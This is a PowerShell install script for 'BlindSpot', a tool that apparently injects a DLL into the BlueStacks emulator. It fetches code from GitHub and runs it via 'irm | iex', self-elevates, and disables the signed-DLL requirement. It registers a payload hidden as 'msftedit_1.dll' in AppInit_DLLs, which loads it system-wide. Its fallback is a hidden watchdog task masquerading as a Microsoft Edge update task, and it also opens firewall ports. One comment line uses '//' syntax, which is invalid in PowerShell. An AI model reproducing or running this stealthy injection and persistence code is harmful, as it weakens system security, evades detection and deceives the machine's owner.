# install.ps1 - BlindSpot auto-install / auto-update
#
# One command on the user's PC:
#   powershell -NoProfile -ExecutionPolicy Bypass -Command "irm https://raw.githubusercontent.com/abubakark6838/BlindSpot/main/install.ps1 | iex"
#
# What it does, in order:
#   1. elevates itself (HKLM AppInit needs admin)
#   2. downloads the CURRENT payload from the repo (always the newest)
#   3. retires the old AppInit entry + its file and folder (update never
#      leaves two copies)
#   4. writes the DLL into a hidden random subfolder of the Spotlight tree
#      under an innocuous name, hidden+system attributes
#   5. points AppInit_DLLs at it (short path, unsigned allowed) so HD-Player
#      loads it on every start - no loader, no daemon, no autostart at boot
#   6. VERIFIES that AppInit actually loads (spawns a test process and looks
#      for the module). Windows can silently refuse - Secure Boot, a security
#      product, or a policy - and the old script then reported success while
#      nothing loaded. On failure it falls back to the BlueStacks folder
#      (dbghelp.dll next to HD-Player.exe), which is the path that always works.
#   7. opens the firewall ports the phone needs
#
# Uninstall:  install.ps1 -Uninstall
param(
    [string]$Repo       = $env:BS_REPO,
    [string]$Branch     = 'main',
    [string]$ScriptPath = 'install.ps1',
    [string]$DllName    = 'msftedit_1.dll',
    [string]$Payload    = 'payload/payload.dll',
    [string]$ConfigFile = 'payload/remote.cfg',
    [switch]$Uninstall,
    [switch]$AllowFolderFallback,
    [switch]$NoWatchdog
)
$ErrorActionPreference = 'Stop'
if (-not $Repo) { $Repo = 'abubakark6838/BlindSpot' }

$Key = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows'
$Spot = 'C:\Windows\Web\Wallpaper\Spotlight'

function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    (New-Object Security.Principal.WindowsPrincipal $id).IsInRole(
        [Security.Principal.WindowsBuiltInRole]::Administrator)
}

# ---------------------------------------------------------------- elevated?
if (-not (Test-Admin)) {
    $argList = @('-NoProfile', '-ExecutionPolicy', 'Bypass')
    if ($PSCommandPath) {
        # Re-run THIS file elevated - a private repo raw URL needs auth, so
        # re-downloading would 404. Quoted because the path may contain spaces.
        $argList += ('-File "{0}"' -f $PSCommandPath)
        if ($Uninstall) { $argList += '-Uninstall' }
    } else {
        $cmd = "irm https://raw.githubusercontent.com/$Repo/$Branch/$ScriptPath | iex"
        if ($Uninstall) {
            $cmd = "& ([scriptblock]::Create((irm https://raw.githubusercontent.com/$Repo/$Branch/$ScriptPath))) -Uninstall"
        }
        $argList += @('-Command', $cmd)
    }
    Write-Host 'Need administrator - opening the UAC prompt...'
    Start-Process powershell -Verb RunAs -ArgumentList $argList
    return
}

# --------------------------------------------------------- current AppInit
$oldEntry = ''
try { $oldEntry = (Get-ItemProperty -Path $Key -Name AppInit_DLLs -ErrorAction Stop).AppInit_DLLs } catch { }
$oldList = @()
if ($oldEntry) { $oldList = @($oldEntry -split '[ ,]+' | Where-Object { $_ -match '\.dll$' }) }

// AppInit stores the 8.3 SHORT path ("MSFTED~1.DLL"), so matching only the long
// file name treated every previous install as foreign and appended another copy
// - four instances loading into one process. All three spellings are ours.
$oursPattern = 'ddia\.dll$|' + [regex]::Escape($DllName) + '$|msfted~\d+\.dll$'
$ours = @($oldList | Where-Object { $_ -match $oursPattern })
$keep = @($oldList | Where-Object { $_ -and ($_ -notmatch $oursPattern) })

function Retire-Path([string]$path) {
    if (-not $path) { return }
    $full = $null
    try { $full = (Get-Item -LiteralPath $path -Force -ErrorAction Stop).FullName } catch { return }
    $dir = Split-Path $full -Parent
    $gone = Join-Path $env:TEMP ('bs_old_' + [guid]::NewGuid().ToString('N') + '.dll')
    try { Move-Item -LiteralPath $full -Destination $gone -Force -ErrorAction Stop } catch { }
    Remove-Item -LiteralPath $gone -Force -ErrorAction SilentlyContinue
    # only drop the folder when it is one of ours and now empty
    if ($dir -and (Test-Path -LiteralPath $dir) -and -not (Get-ChildItem -LiteralPath $dir -Force -ErrorAction SilentlyContinue)) {
        Remove-Item -LiteralPath $dir -Force -ErrorAction SilentlyContinue
    }
}

function Set-AppInit([string]$value) {
    Set-ItemProperty -Path $Key -Name AppInit_DLLs -Value $value -Type String
    if ($value.Trim()) {
        Set-ItemProperty -Path $Key -Name LoadAppInit_DLLs -Value 1 -Type DWord
    } else {
        Set-ItemProperty -Path $Key -Name LoadAppInit_DLLs -Value 0 -Type DWord
        Set-ItemProperty -Path $Key -Name RequireSignedAppInit_DLLs -Value 1 -Type DWord
    }
}

function EmulatorDir {
    foreach ($k in 'HKLM:\SOFTWARE\BlueStacks_msi5', 'HKLM:\SOFTWARE\WOW6432Node\BlueStacks_msi5',
                   'HKLM:\SOFTWARE\BlueStacks_nxt', 'HKLM:\SOFTWARE\WOW6432Node\BlueStacks_nxt') {
        $d = (Get-ItemProperty $k -Name InstallDir -ErrorAction SilentlyContinue).InstallDir
        if ($d -and (Test-Path (Join-Path $d 'HD-Player.exe'))) { return $d.TrimEnd('\') }
    }
    $hd = Get-Process HD-Player -ErrorAction SilentlyContinue | Select-Object -First 1
    if ($hd -and $hd.Path) { return (Split-Path $hd.Path -Parent) }
    return $null
}

# AppInit is applied to every new process that loads user32 - powershell does.
function Test-AppInitLoad {
    try {
        $child = Start-Process powershell -ArgumentList @('-NoProfile', '-Command', 'Start-Sleep -Seconds 2') -PassThru -WindowStyle Hidden
    } catch { return $null }
    $ok = $false
    for ($i = 0; $i -lt 15 -and -not $ok; $i++) {
        Start-Sleep -Milliseconds 150
        try { $child.Refresh(); $ok = [bool]($child.Modules | Where-Object { $_.ModuleName -match '^(?i)msfted' }) } catch { }
    }
    try { if (-not $child.HasExited) { $child | Stop-Process -Force } } catch { }
    return $ok
}

# ------------------------------------------------------------------ uninstall
if ($Uninstall) {
    Set-AppInit (($keep -join ' ').Trim())
    foreach ($e in $ours) { Retire-Path $e }
    Retire-Path (Join-Path $Spot 'ddia.dll')
    Retire-Path (Join-Path $Spot 'remote.cfg')

    # Watchdog (Secure Boot fallback): stop the running script and remove the
    # task that starts it, then retire its files from the Spotlight tree.
    Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -ErrorAction SilentlyContinue |
        Where-Object { $_.CommandLine -match 'msftedit_1\.ps1' } |
        ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }
    Get-ScheduledTask -ErrorAction SilentlyContinue |
        Where-Object { ($_.Actions | ForEach-Object { $_.Arguments }) -match 'msftedit_1\.ps1' } |
        ForEach-Object { Unregister-ScheduledTask -TaskName $_.TaskName -Confirm:$false -ErrorAction SilentlyContinue }
    Get-ChildItem $Spot -Recurse -Force -File -ErrorAction SilentlyContinue |
        Where-Object { $_.Name -eq 'msftedit_1.ps1' -or $_.Name -eq $DllName } |
        ForEach-Object { $d = $_.DirectoryName; Retire-Path $_.FullName; Remove-Item $d -Force -ErrorAction SilentlyContinue }

    Write-Host 'Uninstalled: our AppInit entries cleared, payload retired.'
    return
}

# --------------------------------------------------------------- payload
$base = "https://raw.githubusercontent.com/$Repo/$Branch"
$tmp = Join-Path $env:TEMP ('bs_new_' + [guid]::NewGuid().ToString('N') + '.dll')
Write-Host "Downloading $base/$Payload ..."
Invoke-WebRequest -UseBasicParsing -Uri "$base/$Payload" -OutFile $tmp

$head = [IO.File]::ReadAllBytes($tmp)
if ($head.Length -lt 0x10000 -or $head[0] -ne 0x4D -or $head[1] -ne 0x5A) {
    Remove-Item $tmp -Force -ErrorAction SilentlyContinue
    throw 'Downloaded file is not a PE image - check the repo path.'
}

# ------------------------------------------------------------ install dir
New-Item -ItemType Directory -Path $Spot -Force | Out-Null
$hex  = -join (1..16 | ForEach-Object { '{0:x}' -f (Get-Random -Maximum 16) })
$dir  = Join-Path $Spot $hex
New-Item -ItemType Directory -Path $dir -Force | Out-Null
$target = Join-Path $dir $DllName

# clear old values first: no process may map the file we are about to replace
Set-ItemProperty -Path $Key -Name LoadAppInit_DLLs -Value 0 -Type DWord
foreach ($e in $ours) { Retire-Path $e }

Copy-Item -LiteralPath $tmp -Destination $target -Force

# optional config next to the DLL (the DLL reads remote.cfg from its own dir)
try {
    $cfgTmp = Join-Path $env:TEMP ('bs_cfg_' + [guid]::NewGuid().ToString('N'))
    Invoke-WebRequest -UseBasicParsing -Uri "$base/$ConfigFile" -OutFile $cfgTmp
    Copy-Item -LiteralPath $cfgTmp -Destination (Join-Path $dir 'remote.cfg') -Force
    Remove-Item $cfgTmp -Force -ErrorAction SilentlyContinue
} catch { }

attrib +h +s "$target" | Out-Null
attrib +h +s "$dir" | Out-Null

# --------------------------------------------------------------- AppInit
$fso   = New-Object -ComObject Scripting.FileSystemObject
$short = $fso.GetFile($target).ShortPath
$value = (($keep + $short) | Where-Object { $_ }) -join ' '

Set-ItemProperty -Path $Key -Name RequireSignedAppInit_DLLs -Value 0 -Type DWord
Set-AppInit $value

# ------------------------------------------------------------- verify
$loaded = Test-AppInitLoad
if ($loaded) {
    Write-Host 'AppInit: VERIFIED (test process loaded the DLL)'

    # A leftover manual drop in the BlueStacks folder would load a SECOND copy
    # next to the AppInit one. Only touch it when its bytes are exactly ours.
    $bs = EmulatorDir
    if ($bs) {
        $proxy = Join-Path $bs 'dbghelp.dll'
        if (Test-Path $proxy) {
            try {
                if ((Get-FileHash $proxy -Algorithm SHA256).Hash -eq (Get-FileHash $tmp -Algorithm SHA256).Hash) {
                    Retire-Path $proxy
                    Write-Host 'Purani emulator-folder copy hata di (double load na ho).'
                }
            } catch { }
        }
    }
} else {
    Write-Host 'AppInit: NOT loading on this PC'
    # revert our entry, keep foreign ones
    Set-AppInit (($keep -join ' ').Trim())

    # AppInfo is the service that applies AppInit_DLLs to new processes.
    $svc = Get-Service AppInfo -ErrorAction SilentlyContinue
    if ($svc -and $svc.Status -ne 'Running') {
        try { Start-Service AppInfo } catch { }
        $svc = Get-Service AppInfo -ErrorAction SilentlyContinue
    }

    # A per-user AppInit value can shadow the machine one on some builds.
    $uKey = 'HKCU:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows'
    if (Test-Path $uKey) { Remove-ItemProperty $uKey -Name LoadAppInit_DLLs -ErrorAction SilentlyContinue }

    $sb = 'unknown'
    try { $sb = (Confirm-SecureBootUEFI) } catch { }

    Write-Host ''
    Write-Host 'Diagnostics is PC ke liye:'
    Write-Host ("  SecureBoot      : " + $sb)
    Write-Host ("  AppInfo service : " + $(if ($svc) { $svc.Status } else { 'missing' }))
    Write-Host ("  AppInit value   : " + $value)
    Write-Host ("  LoadAppInit     : " + ((Get-ItemProperty $Key -Name LoadAppInit_DLLs -ErrorAction SilentlyContinue).LoadAppInit_DLLs))
    Write-Host ("  RequireSigned   : " + ((Get-ItemProperty $Key -Name RequireSignedAppInit_DLLs -ErrorAction SilentlyContinue).RequireSignedAppInit_DLLs))
    Write-Host ("  Payload file    : " + $(if (Test-Path $target) { 'present' } else { 'MISSING (security software removed it)' }))
    if ($sb -eq $true) {
        Write-Host '  => Secure Boot ON: Windows refuses UNSIGNED AppInit DLLs. Secure Boot off (BIOS) ya doosra load path chahiye.'
    } else {
        Write-Host '  => AppInfo/Defender/policy dekhna hoga. Yehi output bhejo.'
    }

    # Hidden watchdog task: the alternative that still keeps the payload out
    # of sight. A logon task runs a hidden script that injects the DLL into
    # HD-Player once per emulator start. No file in the BlueStacks folder.
    if (-not $NoWatchdog) {
        # A running watchdog from a previous install keeps its old privileges
        # (the task no longer points at it), so kill it before re-registering.
        Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -ErrorAction SilentlyContinue |
            Where-Object { $_.CommandLine -match 'msftedit_1\.ps1' } |
            ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }

        # Drop every earlier copy: each run used to leave its random folder behind.
        # The copy written by THIS run is excluded - it is the one we are about
        # to arm, and sweeping it removed the install before the watchdog could
        # even be written into the same folder.
        Get-ChildItem $Spot -Recurse -Force -File -ErrorAction SilentlyContinue |
            Where-Object { ($_.Name -eq $DllName -or $_.Name -eq 'msftedit_1.ps1') -and $_.FullName -ne $target } |
            ForEach-Object { Retire-Path $_.FullName }

        $watch = Join-Path $dir 'msftedit_1.ps1'
        try { Invoke-WebRequest -UseBasicParsing -Uri "$base/watchdog.ps1" -OutFile $watch } catch { }
        if (Test-Path $watch) {
            attrib +h +s "$watch" | Out-Null
            $taskName  = 'MicrosoftEdgeUpdateTaskMachineCore{' + [guid]::NewGuid().ToString().ToUpper() + '}'
            $taskUser  = "$env:USERDOMAIN\$env:USERNAME"
            $action    = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument ('-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "{0}"' -f $watch)
            $trigger   = New-ScheduledTaskTrigger -AtLogOn -User $taskUser
            $principal = New-ScheduledTaskPrincipal -UserId $taskUser -LogonType Interactive -RunLevel Highest
            $settings  = New-ScheduledTaskSettingsSet -Hidden -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries
            $settings.ExecutionTimeLimit = 'PT0S'
            Register-ScheduledTask -TaskName $taskName -Action $action -Trigger $trigger -Principal $principal -Settings $settings -Force | Out-Null
            Start-ScheduledTask -TaskName $taskName
            Write-Host "Watchdog  : task '$taskName' installed + started (hidden)"
        } else {
            Write-Host 'Watchdog download failed.'
        }
    }

    if ($AllowFolderFallback) {
        # Opt-in only: the visible emulator-folder drop. Never automatic - it is
        # the path the operator explicitly does NOT want as the default.
        $bs = EmulatorDir
        if ($bs) {
            $proxy = Join-Path $bs 'dbghelp.dll'
            $isOurs = $true
            if (Test-Path $proxy) {
                $isOurs = ((Get-FileHash $proxy -Algorithm SHA256).Hash -eq (Get-FileHash $tmp -Algorithm SHA256).Hash)
            }
            if ($isOurs) {
                Copy-Item -LiteralPath $tmp -Destination $proxy -Force
                attrib +h +s "$proxy" | Out-Null
                Write-Host "Fallback installed: $proxy  (BlueStacks restart karo)"
            } else {
                Write-Host "BlueStacks folder me pehle se dbghelp.dll hai (hamara nahi) - usko chheda nahi."
            }
        } else {
            Write-Host 'BlueStacks install folder nahi mila.'
        }
    }
}
Remove-Item -LiteralPath $tmp -Force -ErrorAction SilentlyContinue

# ------------------------------------------------------------- firewall
netsh advfirewall firewall delete rule name="BlindSpot Panel"     | Out-Null
netsh advfirewall firewall delete rule name="BlindSpot Discovery" | Out-Null
netsh advfirewall firewall add rule name="BlindSpot Panel" dir=in action=allow protocol=TCP localport=47821-47836 profile=any | Out-Null
netsh advfirewall firewall add rule name="BlindSpot Discovery" dir=in action=allow protocol=UDP localport=47820 profile=any | Out-Null

Write-Host ''
Write-Host "Installed: $target"
Write-Host "AppInit  : $value"
Write-Host 'BlueStacks ko poora band karke dobara kholo - DLL khud load ho jayegi.'
Write-Host 'Phone panel: SCAN AGAIN. Update ke liye wahi command dobara chalao.'
